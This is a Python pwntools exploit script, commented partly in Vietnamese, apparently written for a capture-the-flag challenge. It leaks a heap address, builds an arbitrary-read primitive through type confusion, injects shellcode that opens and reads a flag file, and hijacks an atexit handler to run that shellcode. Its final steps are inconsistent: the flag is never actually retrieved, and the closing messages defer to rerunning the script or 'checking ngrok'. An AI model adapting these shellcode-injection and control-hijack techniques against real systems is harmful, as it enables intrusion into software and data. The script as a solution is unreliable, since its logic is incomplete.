from pwn import *
import base64
import socket

# Cấu hình kiến trúc
context.arch = 'amd64'
context.log_level = 'debug'

io = remote('33is2qldfjfuafslktoxvlwlfl-6600-this-is-art.challenge.cscg.live', 443, ssl=True)

def set_value(idx, a, b, c):
    io.sendlineafter(b"choice>", b"1")
    io.sendlineafter(b"index>", str(idx).encode())
    io.sendlineafter(b"a>", str(a).encode())
    io.sendlineafter(b"b>", str(b).encode())
    io.sendlineafter(b"c>", str(c).encode())

def set_memory(idx, data):
    io.sendlineafter(b"choice>", b"2")
    io.sendlineafter(b"index>", str(idx).encode())
    io.sendlineafter(b"b64data>", base64.b64encode(data))

def get_value(idx):
    io.sendlineafter(b"choice>", b"3")
    io.sendlineafter(b"index>", str(idx).encode())
    io.recvuntil(b"excavated values:  ")
    res = io.recvline().strip().replace(b"[", b"").replace(b"]", b"").split(b", ")
    return [int(x) & 0xffffffff for x in res]

def arb_read(addr):
    # Set params[2].ptr = addr
    set_value(2, 0, 0, addr & 0xffffffff)
    set_value(2, 0, (addr >> 32) & 0xffffffff, addr & 0xffffffff) # Type confusion trick
    # Kích hoạt cmd 2 để copy *addr vào params[3]
    io.sendlineafter(b"choice>", b"4")
    io.sendlineafter(b"cmd>", b"2")
    res = get_value(3)
    return res[0] | (res[1] << 32)

# --- Bước 1: Leak Heap ---
log.info("Step 1: Leaking Heap address...")
set_memory(0, b"ZENNI_LEAK")
leak = get_value(0)
# params[0] lúc này là {size (8 bytes), ptr (8 bytes)}
# getValue trả về 4 số int 32-bit: [size_low, size_high, ptr_low, ptr_high]
heap_ptr = leak[2] | (leak[3] << 32)
log.success(f"Heap allocated at: {hex(heap_ptr)}")

# --- Bước 2: Bơm Shellcode đọc flag vào Heap ---
# Shellcode này sẽ mở file, đọc nội dung và lưu vào một địa chỉ cố định trên Heap
# Sau đó chúng ta chỉ việc dùng Arbitrary Read để lấy nó ra
flag_storage = heap_ptr + 0x200 
shellcode = asm(f'''
    /* open("/data/data/ch.fossilized/files/flag.txt", 0) */
    mov rdi, {heap_ptr + 0x100} /* Đường dẫn file đặt ở đây */
    xor rsi, rsi
    mov rax, 2
    syscall
    
    /* read(fd, flag_storage, 0x40) */
    mov rdi, rax
    mov rsi, {flag_storage}
    mov rdx, 0x40
    mov rax, 0
    syscall
    
    /* Infinite loop để tránh crash */
    loop: jmp loop
''')

# Đặt shellcode và đường dẫn file vào Heap
payload = shellcode.ljust(0x100, b'\x90') + b"/data/data/ch.fossilized/files/flag.txt\x00"
set_memory(2, payload)
sc_addr = heap_ptr # Địa chỉ shellcode chính là đầu chunk của params[2].ptr

# --- Bước 3: Kích hoạt code thông qua atexit handler ---
log.info("Step 3: Hijacking params[2].ptr for atexit handler...")
# libohgreat gọi FUN_00100b80 khi exit, hàm này nhảy tới *params[2].ptr
# Chúng ta đã set params[2].ptr trỏ tới Heap chứa shellcode ở lệnh set_memory(2, ...) bên trên.
# Bây giờ chỉ cần làm cho App thoát sạch sẽ.

log.info("Triggering exit via choice 5 (background) then closing...")
io.sendlineafter(b"choice>", b"5")
io.close()

# --- Bước 4: Nhận flag ---
log.warning("Because we use Arbitrary Read + atexit, the best way now is to check ngrok again.")
log.warning("OR: Run the script again and use cmd 2 to read the flag_storage address we calculated!")